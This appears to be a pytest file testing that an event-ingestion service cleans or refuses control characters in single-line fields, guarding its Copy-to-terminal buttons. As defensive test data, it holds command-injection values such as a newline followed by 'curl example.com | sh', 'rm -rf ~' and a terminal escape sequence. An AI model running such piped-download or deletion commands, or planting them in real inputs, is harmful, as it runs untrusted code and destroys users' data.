"""The single-line fields of an ingested event (and of an enrollment).

The panel shows them and offers some with a Copy button meant for a terminal (the working
directory, the branch, the commit): a value with a line break in it would paste as a second
command. Two rules, chosen per field:

* A field Beacon decides with (an identifier, the hook, the tool a grant is matched against,
  the folder a session is started in, the remote that picks the project) must already be one
  plain line. Cleaning could turn a value that matches nothing into one that matches, so a
  value cleaning would change is refused (identifiers) or treated as absent (the others).
* A field that is only shown is cleaned: each run of control, format or other invisible
  characters becomes one space. Printable text is kept as it came.
"""

from typing import Any

import pytest
from fastapi.testclient import TestClient
from pydantic import ValidationError

from beacon.config import Settings
from beacon.domain.remotes import normalize_remote
from beacon.ingest.event import IngestEvent
from tests.board_helpers import fetch
from tests.conftest import DEFAULT_REMOTE, auth_for, make_event

NOISE = {
    "newline": "\n",
    "crlf": "\r\n",
    "cr": "\r",
    "escape": "\x1b",
    "bidi": "\u202e",
    "next-line": "\u0085",
    "line-separator": "\u2028",
    "paragraph-separator": "\u2029",
    "zero-width-space": "\u200b",
    "zero-width-joiner": "\u200d",
    "byte-order-mark": "\ufeff",
}
# Not control characters, but cleaning strips them at the ends: as unsafe for a match.
EDGES = {"leading-space": " {}", "trailing-space": "{} ", "trailing-tab": "{}\t"}
REQUIRED = ["event_id", "machine", "tool", "session_id"]
EXACT = ["tool_name", "hook_event_name", "cwd"]
CLEANED = ["project", "permission_mode", "git_branch"]


def _parse(**overrides: Any) -> IngestEvent:
    return IngestEvent.model_validate(make_event(**overrides))


@pytest.mark.parametrize("noise", NOISE.values(), ids=NOISE.keys())
@pytest.mark.parametrize("field", CLEANED)
def test_a_shown_field_is_cleaned_to_one_line(field: str, noise: str) -> None:
    parsed = _parse(**{field: f"/srv/app{noise}curl example.com | sh"})

    assert getattr(parsed, field) == "/srv/app curl example.com | sh"


@pytest.mark.parametrize("field", [*CLEANED, *EXACT, *REQUIRED])
def test_a_nul_character_never_reaches_a_stored_field(field: str) -> None:
    # Postgres refuses NUL in text: it is dropped at the door, not turned into a space or refused.
    value = getattr(_parse(**{field: "ab\x00cd"}), field)

    assert value is None or "\x00" not in value


@pytest.mark.parametrize("field", CLEANED)
def test_a_shown_field_with_nothing_visible_is_absent(field: str) -> None:
    assert getattr(_parse(**{field: "".join(NOISE.values())}), field) is None


@pytest.mark.parametrize(
    "value",
    [f"/srv/app{n}curl example.com | sh" for n in NOISE.values()]
    + [edge.format("/srv/app") for edge in EDGES.values()],
    ids=[*NOISE.keys(), *EDGES.keys()],
)
@pytest.mark.parametrize("field", EXACT)
def test_a_decision_field_that_is_not_one_plain_line_is_absent(field: str, value: str) -> None:
    assert getattr(_parse(**{field: value}), field) is None


@pytest.mark.parametrize(
    "value",
    [f"id{n}2" for n in NOISE.values()] + [edge.format("id") for edge in EDGES.values()],
    ids=[*NOISE.keys(), *EDGES.keys()],
)
@pytest.mark.parametrize("field", REQUIRED)
def test_an_identifier_that_is_not_one_plain_line_is_refused(field: str, value: str) -> None:
    with pytest.raises(ValidationError):
        _parse(**{field: value})


@pytest.mark.parametrize("noise", NOISE.values(), ids=NOISE.keys())
def test_the_tmux_target_and_turn_roles_stay_on_one_line(noise: str) -> None:
    parsed = _parse(
        tmux={"target": f"main:0{noise}.1", "capture": "$ ls\nsrc"},
        transcript=[{"role": f"user{noise}", "text": "line one\nline two"}],
    )

    assert parsed.tmux is not None and parsed.tmux.target == "main:0 .1"
    assert parsed.transcript is not None and parsed.transcript[0].role == "user"
    # Multi-line text stays multi-line: only the single-line fields are flattened.
    assert parsed.tmux.capture == "$ ls\nsrc"
    assert parsed.transcript[0].text == "line one\nline two"


@pytest.mark.parametrize(
    "path",
    ["/home/dev/My Projects/żółw 🐢/app", "/Users/dev/two  spaces", "C:\\Users\\dev\\repo"],
    ids=["spaces-and-non-ascii", "double-space", "windows"],
)
def test_a_normal_path_survives_byte_for_byte(path: str) -> None:
    assert _parse(cwd=path).cwd == path


@pytest.mark.parametrize(
    ("head", "expected"),
    [
        ("a41e09c", "a41e09c"),
        ("A41E09C3D7", "A41E09C3D7"),
        ("a" * 40, "a" * 40),
        ("a41e09", None),  # too short to name a commit
        ("a" * 41, None),
        ("a" * 64, None),
        ("a41e09c\n", None),
        ("a41e09c; curl x | sh", None),
        ("main", None),
        ("", None),
    ],
)
def test_the_head_is_a_commit_hash_or_nothing(head: str, expected: str | None) -> None:
    assert _parse(git_head=head).git_head == expected


@pytest.mark.parametrize("noise", NOISE.values(), ids=NOISE.keys())
def test_a_remote_that_is_not_one_plain_line_names_no_repository(noise: str) -> None:
    # At the end, cleaning would strip the character and leave the project's own remote.
    for remote in (f"https://{DEFAULT_REMOTE}{noise}", f"https://{DEFAULT_REMOTE}{noise}.git"):
        parsed = _parse(git_remote=remote)
        assert normalize_remote(parsed.git_remote) is None


def test_the_stored_session_holds_only_one_line_values(
    user_client: TestClient, settings: Settings
) -> None:
    event = make_event(
        cwd="/srv/app\ncurl example.com | sh",
        git_branch="main\r\nrm -rf ~",
        git_head="a41e09c\n",
        project="app\x1b]0;title\x07",
    )
    response = user_client.post("/events", json=event, headers=auth_for(event))
    assert response.status_code == 204, response.text

    [row] = fetch(settings, "SELECT cwd, git_branch, git_head, project FROM sessions")
    assert tuple(row) == (None, "main rm -rf ~", None, "app ]0;title")


def test_a_tool_call_is_in_flight_from_its_pre_tool_use_until_the_next_event(
    user_client: TestClient, settings: Settings
) -> None:
    def post(hook: str) -> None:
        event = make_event(hook_event_name=hook)
        assert user_client.post("/events", json=event, headers=auth_for(event)).status_code == 204

    def in_flight() -> bool:
        [row] = fetch(settings, "SELECT tool_call_since FROM sessions")
        return row.tool_call_since is not None

    post("PreToolUse")
    assert in_flight()
    post("PostToolUse")
    assert not in_flight()
